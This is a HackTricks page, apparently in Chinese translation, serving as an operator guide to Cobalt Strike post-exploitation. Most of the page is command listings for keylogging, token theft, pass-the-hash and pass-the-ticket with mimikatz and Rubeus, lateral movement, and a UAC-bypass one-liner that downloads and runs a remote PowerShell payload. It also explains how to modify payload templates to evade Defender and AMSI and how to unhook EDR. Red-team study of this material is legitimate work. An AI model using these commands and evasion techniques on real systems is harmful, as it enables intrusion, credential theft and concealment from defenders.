# Cobalt Strike

{{#include ../banners/hacktricks-training.md}}

### <span class="translation-source-anchor" id="listeners"></span>监听器

### <span class="translation-source-anchor" id="c2-listeners"></span>C2 监听器

`Cobalt Strike -> Listeners -> Add/Edit` 然后你可以选择监听方式、要使用的信标类型（HTTP、DNS、SMB……）等。

### <span class="translation-source-anchor" id="peer2peer-listeners"></span>点对点监听器

这些监听器的信标无需直接与 C2 通信，可以通过其他信标与其通信。

`Cobalt Strike -> Listeners -> Add/Edit` 然后你需要选择 TCP 或 SMB 信标

* **TCP 信标将在所选端口上设置监听器**。要连接到 TCP 信标，请在另一个信标中使用命令 `connect <ip> <port>`
* **SMB 信标将在使用所选名称的管道名称上监听**。要连接到 SMB 信标，需要使用命令 `link [target] [pipe]`。

### <span class="translation-source-anchor" id="generate--host-payloads"></span>生成并托管载荷

#### <span class="translation-source-anchor" id="generate-payloads-in-files"></span>生成载荷文件

`Attacks -> Packages ->`

* **`HTMLApplication`**：用于 HTA 文件
* **`MS Office Macro`**：用于包含宏的 Office 文档
* **`Windows Executable`**：用于 .exe、.dll 或服务 .exe 文件
* **`Windows Executable (S)`**：用于**无阶段**的 .exe、.dll 或服务 .exe 文件（无阶段优于分阶段，IOC 更少）

#### <span class="translation-source-anchor" id="generate--host-payloads-1"></span>生成并托管载荷

`Attacks -> Web Drive-by -> Scripted Web Delivery (S)` 这将生成一个脚本/可执行文件，用于从 Cobalt Strike 下载信标，支持 bitsadmin、exe、PowerShell 和 Python 等格式

#### <span class="translation-source-anchor" id="host-payloads"></span>托管载荷

如果你已经有想要托管在 Web 服务器上的文件，只需前往 `Attacks -> Web Drive-by -> Host File`，然后选择要托管的文件和 Web 服务器配置。

### <span class="translation-source-anchor" id="beacon-options"></span>信标选项

<details>
<summary>信标选项和命令</summary>

```bash
# Execute local .NET binary
execute-assembly </path/to/executable.exe>
# Note that to load assemblies larger than 1MB, the 'tasks_max_size' property of the malleable profile needs to be modified.

# Screenshots
printscreen    # Take a single screenshot via PrintScr method
screenshot     # Take a single screenshot
screenwatch    # Take periodic screenshots of desktop
## Go to View -> Screenshots to see them

# keylogger
keylogger [pid] [x86|x64]
## View > Keystrokes to see the keys pressed

# portscan
portscan [pid] [arch] [targets] [ports] [arp|icmp|none] [max connections] # Inject portscan action inside another process
portscan [targets] [ports] [arp|icmp|none] [max connections]

# Powershell
## Import Powershell module
powershell-import C:\path\to\PowerView.ps1
powershell-import /root/Tools/PowerSploit/Privesc/PowerUp.ps1
powershell <just write powershell cmd here> # Uses the highest supported PowerShell version (not OPSEC-friendly)
powerpick <cmdlet> <args> # This creates a sacrificial process specified by spawnto, and injects UnmanagedPowerShell into it for better opsec (not logging)
powerpick Invoke-PrivescAudit | fl
psinject <pid> <arch> <commandlet> <arguments> # This injects UnmanagedPowerShell into the specified process to run the PowerShell cmdlet.


# User impersonation
## Token generation with creds
make_token [DOMAIN\user] [password] #Create token to impersonate a user in the network
ls \\computer_name\c$ # Try to use generated token to access C$ in a computer
rev2self # Stop using token generated with make_token
## The use of make_token generates event 4624: An account was successfully logged on.  This event is very common in a Windows domain, but can be narrowed down by filtering on the Logon Type.  As mentioned above, it uses LOGON32_LOGON_NEW_CREDENTIALS which is type 9.

# UAC Bypass
elevate svc-exe <listener>
elevate uac-token-duplication <listener>
runasadmin uac-cmstplua powershell.exe -nop -w hidden -c "IEX ((new-object net.webclient).downloadstring('http://10.10.5.120:80/b'))"

## Steal token from pid
## Like make_token but stealing the token from a process
steal_token [pid] # Also, this is useful for network actions, not local actions
## From the API documentation we know that this logon type "allows the caller to clone its current token". This is why the Beacon output says Impersonated <current_username> - it's impersonating our own cloned token.
ls \\computer_name\c$ # Try to use generated token to access C$ in a computer
rev2self # Stop using token from steal_token

## Launch process with nwe credentials
spawnas [domain\username] [password] [listener] #Do it from a directory with read access like: cd C:\
## Like make_token, this will generate Windows event 4624: An account was successfully logged on but with a logon type of 2 (LOGON32_LOGON_INTERACTIVE).  It will detail the calling user (TargetUserName) and the impersonated user (TargetOutboundUserName).

## Inject into process
inject [pid] [x64|x86] [listener]
## From an OpSec point of view: Don't perform cross-platform injection unless you really have to (e.g. x86 -> x64 or x64 -> x86).

## Pass the hash
## This modification process requires patching of LSASS memory which is a high-risk action, requires local admin privileges and not all that viable if Protected Process Light (PPL) is enabled.
pth [pid] [arch] [DOMAIN\user] [NTLM hash]
pth [DOMAIN\user] [NTLM hash]

## Pass the hash through mimikatz
mimikatz sekurlsa::pth /user:<username> /domain:<DOMAIN> /ntlm:<NTLM HASH> /run:"powershell -w hidden"
## Without /run, Mimikatz spawns cmd.exe; an interactive desktop user may see the shell (SYSTEM sessions are not normally visible)
steal_token <pid> #Steal token from process created by mimikatz

## Pass the ticket
## Request a ticket
execute-assembly /root/Tools/SharpCollection/Seatbelt.exe -group=system
execute-assembly C:\path\Rubeus.exe asktgt /user:<username> /domain:<domain> /aes256:<aes_keys> /nowrap /opsec
## Create a new logon session to use with the new ticket (to not overwrite the compromised one)
make_token <domain>\<username> DummyPass
## Write the ticket on the attacker machine from a PowerShell session and load it
[System.IO.File]::WriteAllBytes("C:\Users\Administrator\Desktop\jkingTGT.kirbi", [System.Convert]::FromBase64String("[...ticket...]"))
kerberos_ticket_use C:\Users\Administrator\Desktop\jkingTGT.kirbi

## Pass the ticket from SYSTEM
## Generate a new process with the ticket
execute-assembly C:\path\Rubeus.exe asktgt /user:<USERNAME> /domain:<DOMAIN> /aes256:<AES KEY> /nowrap /opsec /createnetonly:C:\Windows\System32\cmd.exe
## Steal the token from that process
steal_token <pid>

## Extract ticket + Pass the ticket
### List tickets
execute-assembly C:\path\Rubeus.exe triage
### Dump an interesting ticket by LUID
execute-assembly C:\path\Rubeus.exe dump /service:krbtgt /luid:<luid> /nowrap
### Create new logon session, note luid and processid
execute-assembly C:\path\Rubeus.exe createnetonly /program:C:\Windows\System32\cmd.exe
### Insert ticket in generate logon session
execute-assembly C:\path\Rubeus.exe ptt /luid:0x92a8c /ticket:[...base64-ticket...]
### Finally, steal the token from that new process
steal_token <pid>

# Lateral Movement
## If a token was created it will be used
jump [method] [target] [listener]
## Methods:
## psexec                    x86   Use a service to run a Service EXE artifact
## psexec64                  x64   Use a service to run a Service EXE artifact
## psexec_psh                x86   Use a service to run a PowerShell one-liner
## winrm                     x86   Run a PowerShell script via WinRM
## winrm64                   x64   Run a PowerShell script via WinRM
## wmi_msbuild               x64   WMI lateral movement with an MSBuild inline C# task (OPSEC)


remote-exec [method] [target] [command] # remote-exec doesn't return output
## Methods:
## psexec                          Remote execute via Service Control Manager
## winrm                           Remote execute via WinRM (PowerShell)
## wmi                             Remote execute via WMI

## To execute a beacon with wmi (it isn't in the jump command) just upload the beacon and execute it
beacon> upload C:\Payloads\beacon-smb.exe
beacon> remote-exec wmi srv-1 C:\Windows\beacon-smb.exe


# Pass session to Metasploit - Through listener
## On the Metasploit host
msf6 > use exploit/multi/handler
msf6 exploit(multi/handler) > set payload windows/meterpreter/reverse_http
msf6 exploit(multi/handler) > set LHOST eth0
msf6 exploit(multi/handler) > set LPORT 8080
msf6 exploit(multi/handler) > exploit -j

## On cobalt: Listeners > Add and set the Payload to Foreign HTTP. Set the Host to 10.10.5.120, the Port to 8080 and click Save.
beacon> spawn metasploit
## You can only spawn x86 Meterpreter sessions with the foreign listener.

# Pass session to Metasploit - Through shellcode injection
## On metasploit host
msfvenom -p windows/x64/meterpreter_reverse_http LHOST=<IP> LPORT=<PORT> -f raw -o /tmp/msf.bin
## Run msfvenom and prepare the multi/handler listener

## Copy bin file to cobalt strike host
ps
shinject <pid> x64 C:\Payloads\msf.bin #Inject metasploit shellcode in a x64 process

# Pass metasploit session to cobalt strike
## Generate stageless Beacon shellcode: go to Attacks > Packages > Windows Executable (S), select the listener, choose Raw output, and enable the x64 payload.
## Use post/windows/manage/shellcode_inject in metasploit to inject the generated cobalt srike shellcode


# Pivoting
## Open a socks proxy in the teamserver
beacon> socks 1080

# SSH connection
beacon> ssh 10.10.17.12:22 username password
```

</details>

### <span class="translation-source-anchor" id="custom-implants--linux-beacons"></span>自定义植入程序 / Linux 信标

- 自定义代理只需使用 Cobalt Strike Team Server 的 HTTP/S 协议（默认的 Malleable C2 配置文件）进行注册/签到并接收任务。实现配置文件中定义的相同 URI/标头/元数据加密，即可复用 Cobalt Strike UI 来下发任务和查看输出。<sup>[[1]](#references)[[4]](#references)[[5]](#references)[[6]](#references)[[7]](#references)</sup>
- Aggressor 脚本（例如 `CustomBeacon.cna`）可以封装非 Windows Beacon 的载荷生成流程，让操作员能够选择监听器并直接从 GUI 生成 ELF 载荷。
- 向 Team Server 暴露的 Linux 任务处理程序示例：`sleep`、`cd`、`pwd`、`shell`（执行任意命令）、`ls`、`upload`、`download` 和 `exit`。这些处理程序会映射到 Team Server 所需的任务 ID，且必须在服务器端实现，才能以正确格式返回输出。
- 在 Linux 上，可以使用 [TrustedSec 的 ELFLoader](https://github.com/trustedsec/ELFLoader) 在进程内加载 Beacon Object Files，从而添加 BOF 支持（也支持 Outflank 风格的 BOF）， 使模块化的后渗透操作能够在植入体的上下文/权限中运行，而无需生成新进程。<sup>[[2]](#references)[[3]](#references)</sup>
  关于 Linux 加载器格式和进程边界的注意事项，以及单独的 BOF 任务示例，请参阅 [Linux BOF 加载器格式和进程边界](../linux-hardening/post-exploitation/linux-fileless-execution.md#linux-bof-loader-formats-and-process-boundaries)。
- 在自定义 Beacon 中嵌入 SOCKS 处理程序，以保持与 Windows Beacon 相同的横向转发能力：当操作员运行 `socks <port>` 时，植入体应打开本地代理，将操作员的工具流量经由遭入侵的 Linux 主机转发到内部网络。

## <span class="translation-source-anchor" id="opsec"></span>操作安全

### Execute-Assembly

**`execute-assembly`** 会使用**牺牲进程**，通过远程进程注入执行指定程序。这种做法会产生大量可疑痕迹，因为要将代码注入进程，必须调用每个 EDR 都会监控的 Windows API。不过，也有一些自定义工具可以用于在同一进程中加载内容：

- [https://github.com/anthemtotheego/InlineExecute-Assembly](https://github.com/anthemtotheego/InlineExecute-Assembly)
- [https://github.com/kyleavery/inject-assembly](https://github.com/kyleavery/inject-assembly)
- 在 Cobalt Strike 中，也可以使用 BOF（Beacon Object Files）：[https://github.com/CCob/BOF.NET](https://github.com/CCob/BOF.NET)

Aggressor 脚本 `https://github.com/outflanknl/HelpColor` 会在 Cobalt Strike 中创建 `helpx` 命令，用颜色标注命令类型：BOF 为绿色，Frok&Run 等为黄色， ProcessExecution、注入等则为红色。这样有助于了解哪些命令更隐蔽。

### <span class="translation-source-anchor" id="modern-in-process-post-execution"></span>现代进程内后执行

近期版本增加了两种替代方案，以应对传统 COFF BOF 的限制：

- **Beacon Interpreter** 会在 Team Server 上将 C 编译为中间字节码，并在嵌入 Beacon 的虚拟机中执行。字节码仍然是数据，而非原生可执行代码，因此无需像加载 BOF 时通常那样额外分配可执行内存，也无需进行从 RW 到 RX 的权限转换。脚本可以导入 Beacon API，并声明 BOF 风格的动态函数解析（DFR）原型。
- **BOF-PE** 会在当前 Beacon 中加载完整的 EXE 或 DLL。这种格式支持常规 PE 导入、异常处理、更丰富的 C++ 功能和外部库，同时保留 Beacon API。它比小型 COFF BOF 开销更大，因此只有在确实需要额外运行时环境时才应选择它。

```bash
# Compile a C script on the Team Server and execute its bytecode
beacon-interpreter /path/to/script.c

# Execute a BOF-PE in the current Beacon
inline-execute-pe /path/to/tool.x64.exe
```

这些机制可以减少与加载器有关的信号，但无法减少脚本操作或 Windows API 调用产生的遥测信息。<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="act-as-the-user"></span>模拟用户身份

你可以查看 `Seatbelt.exe LogonEvents ExplicitLogonEvents PoweredOnEvents` 等事件： 

- 安全日志事件 ID 4624——检查所有交互式登录，以了解通常的工作时段。
- 系统日志事件 ID 12、13——检查关机、启动和睡眠的频率。
- 安全日志事件 ID 4624/4625——检查入站的有效/无效 NTLM 尝试。
- 安全日志事件 ID 4648——使用明文凭据登录时会生成此事件。如果由某个进程触发，则该二进制文件可能在配置文件或代码中以明文形式保存了这些凭据。

在 Cobalt Strike 中使用 `jump` 时，最好使用 `wmi_msbuild` 方法，让新进程看起来更像合法进程。

### <span class="translation-source-anchor" id="use-computer-accounts"></span>使用计算机帐户

防御人员通常会检查用户产生的异常行为，**并在监控中排除服务帐户和以 `*$` 结尾的计算机帐户**。你可以利用这些帐户进行横向移动或权限提升。

### <span class="translation-source-anchor" id="use-stageless-payloads"></span>使用无阶段载荷

无阶段载荷比分阶段载荷产生的动静更小，因为它们不需要从 C2 服务器下载第二阶段。这意味着初始连接之后不会产生任何网络流量，因此不易被基于网络的防御机制检测到。

### <span class="translation-source-anchor" id="tokens--token-store"></span>令牌与令牌存储

窃取或生成令牌时要小心，因为 EDR 可能会枚举线程令牌，并检测到进程中存在**属于其他用户**的令牌，甚至是 SYSTEM 令牌。

这样就可以**按信标**存储令牌，无需反复窃取同一个令牌。这在横向移动或需要多次使用被盗令牌时很有用：

- `token-store steal <pid>`
- `token-store steal-and-use <pid>`
- 显示 token-store
- `token-store use <id>`
- `token-store remove <id>`
- 令牌存储 删除全部

进行横向移动时，通常**窃取令牌比生成新令牌**或执行哈希传递攻击更好。

### <span class="translation-source-anchor" id="guardrails"></span>防护措施

Cobalt Strike 有一项名为 **Guardrails**（防护措施）的功能，可帮助阻止使用某些可能被防御人员检测到的命令或执行此类操作。可以将 Guardrails 配置为阻止特定命令，例如 `make_token`、`jump`、`remote-exec` 等常用于横向移动或权限提升的命令。

此外，仓库 [https://github.com/Arvanaghi/CheckPlease/wiki/System-Related-Checks](https://github.com/Arvanaghi/CheckPlease/wiki/System-Related-Checks) 中还包含一些检查项和建议，可供你在执行载荷前参考。

### <span class="translation-source-anchor" id="tickets-encryption"></span>票据加密

在 AD 环境中，请注意票据的加密方式。默认情况下，一些工具会对 Kerberos 票据使用 RC4 加密，其安全性低于 AES 加密；而较新的环境默认会使用 AES。监控弱加密算法的防御人员可能会检测到这一点。

### <span class="translation-source-anchor" id="avoid-defaults"></span>避免使用默认值

默认情况下，Cobalt Strike 使用时 SMB 管道的名称为 `msagent_####` 和 `"status_####`。请更改这些名称。可以使用以下命令，在 Cobalt Strike 中检查现有管道的名称：`ls \\.\pipe\`

此外，在 SSH 会话中会创建名为 `\\.\pipe\postex_ssh_####` 的管道。使用 `set ssh_pipename "<new_name>";` 更改它。

此外，在 post-exploitation 攻击中，也可以使用 `set pipename "<new_name>"` 修改管道 `\\.\pipe\postex_####`。

在 Cobalt Strike 配置文件中，还可以修改以下内容：

- 避免使用 `rwx`
- `process-inject {...}` 块中的进程注入行为如何运作（将使用哪些 API）
- `post-ex {…}` 块中的“派生并运行”如何运作
- 睡眠时间
- 要加载到内存中的二进制文件最大大小
- `stage {...}` 块中的内存占用和 DLL 内容
- 网络流量

### <span class="translation-source-anchor" id="sleepmask-and-beacongate"></span>Sleepmask 和 BeaconGate

Sleepmask 会在 Beacon 休眠时转换 Beacon 及其跟踪的堆分配，然后在执行任务时将其还原。当前版本提供了具有规避能力的默认实现，但当内存布局、分配方式或调用栈要求不同时，自定义 Sleepmask BOF 仍然很有用。从 4.13 版开始，默认 Sleepmask 还会伪造通过 BeaconGate 代理的 API 的返回地址。<sup>[[8]](#references)</sup>

**BeaconGate** 将这一设计扩展到 `Sleep` 之外：选定的 WinAPI 调用会被表示为 `FUNCTION_CALL` 结构，并转发给 Sleepmask BOF；后者可以在执行调用时隐藏 Beacon。配置文件可以为一组 API（`Comms`、`Core`、`Cleanup` 或 `All`）启用门控，也可以仅针对单个 API：<sup>[[9]](#references)</sup>

```text
stage {
    set sleep_mask "true";
    set syscall_method "Indirect";

    beacon_gate {
        VirtualAlloc;       # Routed through BeaconGate
        VirtualAllocEx;
        InternetConnectA;
    }
}
```

对于列在 `beacon_gate` 下的 API，门控优先于 `syscall_method`；未列出的 API 仍可使用配置的系统调用方法。`beacon_gate disable` 和 `beacon_gate enable` 可在运行时关闭和启用此功能。不要盲目启用 `All`：像 `ps` 这样的命令会反复调用 `OpenProcess`/`CloseHandle`，而每次调用都对 Beacon 进行隐藏和还原，可能导致 CPU 使用率飙升。Sleepmask-VS 提供了模拟的 Beacon/Sleepmask 状态，可用于调试自定义门控，而无需反复通过正在运行的植入程序进行测试。<sup>[[9]](#references)</sup>

### <span class="translation-source-anchor" id="noisy-proc-injections"></span>嘈杂的进程注入

向进程注入代码通常会产生很多噪声，这是因为**常规进程通常不会执行此类操作，而且实现方式非常有限**。因此，它可能会被基于行为的检测系统发现。此外，EDR 也可能会扫描网络，检测**包含磁盘上不存在的代码的线程**（不过，使用 JIT 的浏览器等进程通常会出现这种情况）。示例：[https://gist.github.com/jaredcatkinson/23905d34537ce4b5b1818c3e6405c1d2](https://gist.github.com/jaredcatkinson/23905d34537ce4b5b1818c3e6405c1d2)

### <span class="translation-source-anchor" id="spawnas--pid-and-ppid-relationships"></span>Spawnas | PID 和 PPID 关系

生成新进程时，重要的是要**维持正常的父子关系**，以避免被检测到。如果 svchost.exec 正在执行 iexplorer.exe，就会显得可疑，因为在正常的 Windows 环境中，svchost.exe 并不是 iexplorer.exe 的父进程。

在 Cobalt Strike 中生成新的 Beacon 时，默认会创建一个使用 **`rundll32.exe`** 的进程来运行新的监听器。这种做法不够隐蔽，很容易被 EDR 检测到。此外，`rundll32.exe` 运行时没有任何参数，因此显得更加可疑。

使用以下 Cobalt Strike 命令，可以指定一个不同的进程来生成新的信标，从而降低其被检测到的可能性：

```bash
spawnto x86 svchost.exe
```

你也可以在配置文件中更改此设置 **`spawnto_x86` 和 `spawnto_x64`**。

### <span class="translation-source-anchor" id="proxying-attackers-traffic"></span>代理攻击者的流量

攻击者有时需要能够在本地运行工具，即使是在 Linux 机器上，并让受害者的流量到达该工具（例如 NTLM 中继）。

此外，有时执行哈希传递或票据传递攻击时，对攻击者而言，**在自己的 LSASS 进程中添加该哈希或票据**并在本地操作，然后从那里横向移动，比修改受害机器的 LSASS 进程更隐蔽。

不过，你需要**谨慎处理生成的流量**，因为你可能会从后门进程发送不常见的流量（Kerberos？）。为此，你可以转移到浏览器进程（不过，向进程注入代码可能会暴露行踪，因此要考虑如何隐蔽地执行）。


### <span class="translation-source-anchor" id="avoiding-avs"></span>规避杀毒软件

#### <span class="translation-source-anchor" id="avamsietw-bypass"></span>绕过 AV/AMSI/ETW

查看此页面：


{{#ref}}
av-bypass.md
{{#endref}}


#### <span class="translation-source-anchor" id="artifact-kit"></span>工件套件

通常可以在 `/opt/cobaltstrike/artifact-kit` 中找到代码和预编译模板（位于 `/src-common`），它们是 Cobalt Strike 用于生成二进制信标的载荷。

使用 [ThreatCheck](https://github.com/rasta-mouse/ThreatCheck) 检查生成的后门（或仅检查编译后的模板），可以找出是什么导致 Defender 触发检测。通常原因是某个字符串。因此，你只需修改生成后门的代码，使该字符串不会出现在最终的二进制文件中。

修改代码后，只需在同一目录中运行 `./build.sh`，然后将 `dist-pipe/` 文件夹复制到 Windows 客户端的 `C:\Tools\cobaltstrike\ArtifactKit` 中。

```
pscp -r root@kali:/opt/cobaltstrike/artifact-kit/dist-pipe .
```

别忘了加载攻击性脚本 `dist-pipe\artifact.cna`，以告知 Cobalt Strike 使用我们需要的磁盘资源，而不是已加载的资源。

#### <span class="translation-source-anchor" id="resource-kit"></span>资源套件

ResourceKit 文件夹包含 Cobalt Strike 基于脚本的载荷模板，包括 PowerShell、VBA 和 HTA。

使用 [ThreatCheck](https://github.com/rasta-mouse/ThreatCheck) 检查这些模板，可以找出 Defender（在此例中是 AMSI）不接受的内容并进行修改：

```
.\ThreatCheck.exe -e AMSI -f .\cobaltstrike\ResourceKit\template.x64.ps1
```

修改被检测到的代码行后，就可以生成不会被检测到的模板。

别忘了加载攻击性脚本 `ResourceKit\resources.cna`，以告知 Cobalt Strike 使用我们需要的磁盘资源，而不是已加载的资源。

#### <span class="translation-source-anchor" id="function-hooks--syscall"></span>函数挂钩 | 系统调用

函数挂钩是 EDR 检测恶意活动的一种非常常见的方法。Cobalt Strike 允许你使用**系统调用**而非标准 Windows API 调用来绕过这些挂钩，方法是使用 **`None`** 配置；或者使用函数的 `Nt*` 版本并设置为 **`Direct`**， 或者在可变配置文件中使用 **`Indirect`** 选项，直接跳过 `Nt*` 函数。根据系统不同，某种选项可能会比其他选项更隐蔽。

这可以在配置文件中设置，或使用命令 **`syscall-method`**

 不过，这也可能产生很多噪声。

Cobalt Strike 提供的一种用于绕过函数钩子的选项，是使用以下命令移除这些钩子：[**unhook-bof**](https://github.com/Cobalt-Strike/unhook-bof)。

你也可以使用 [**https://github.com/Mr-Un1k0d3r/EDRs**](https://github.com/Mr-Un1k0d3r/EDRs) 或 [**https://github.com/matterpreter/OffensiveCSharp/tree/master/HookDetector**](https://github.com/matterpreter/OffensiveCSharp/tree/master/HookDetector) 检查哪些函数被挂钩了。




<details>
<summary>其他 Cobalt Strike 命令</summary>

```bash
cd C:\Tools\neo4j\bin
neo4j.bat console
http://localhost:7474/ --> Change password
execute-assembly C:\Tools\SharpHound3\SharpHound3\bin\Debug\SharpHound.exe -c All -d DOMAIN.LOCAL



# Change powershell
C:\Tools\cobaltstrike\ResourceKit
template.x64.ps1
# Change $var_code -> $polop
# $x --> $ar
cobalt strike --> script manager --> Load --> Cargar C:\Tools\cobaltstrike\ResourceKit\resources.cna

#artifact kit
cd  C:\Tools\cobaltstrike\ArtifactKit
pscp -r root@kali:/opt/cobaltstrike/artifact-kit/dist-pipe .


```

</details>



## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [Cobalt Strike Linux Beacon（自定义植入程序概念验证）](https://github.com/EricEsquivel/CobaltStrike-Linux-Beacon)
- [2] [TrustedSec ELFLoader 与 Linux BOF](https://github.com/trustedsec/ELFLoader)
- [3] [Outflank nix BOF 模板](https://github.com/outflanknl/nix_bof_template)
- [4] [Unit42 对 Cobalt Strike 元数据加密的分析](https://unit42.paloaltonetworks.com/cobalt-strike-metadata-encryption-decryption/)
- [5] [SANS ISC 关于 Cobalt Strike 流量的日志](https://isc.sans.edu/diary/27968)
- [6] [cs-decrypt-metadata-py](https://blog.didierstevens.com/2021/10/22/new-tool-cs-decrypt-metadata-py/)
- [7] [SentinelOne CobaltStrikeParser](https://github.com/Sentinel-One/CobaltStrikeParser)
- [8] [Cobalt Strike 4.13：迷失于翻译](https://www.cobaltstrike.com/blog/cobalt-strike-413-lost-in-translation)
- [9] [Cobalt Strike 4.10：穿越 BeaconGate](https://www.cobaltstrike.com/blog/cobalt-strike-410-through-the-beacongate?p=6046)
{{#include ../banners/hacktricks-training.md}}
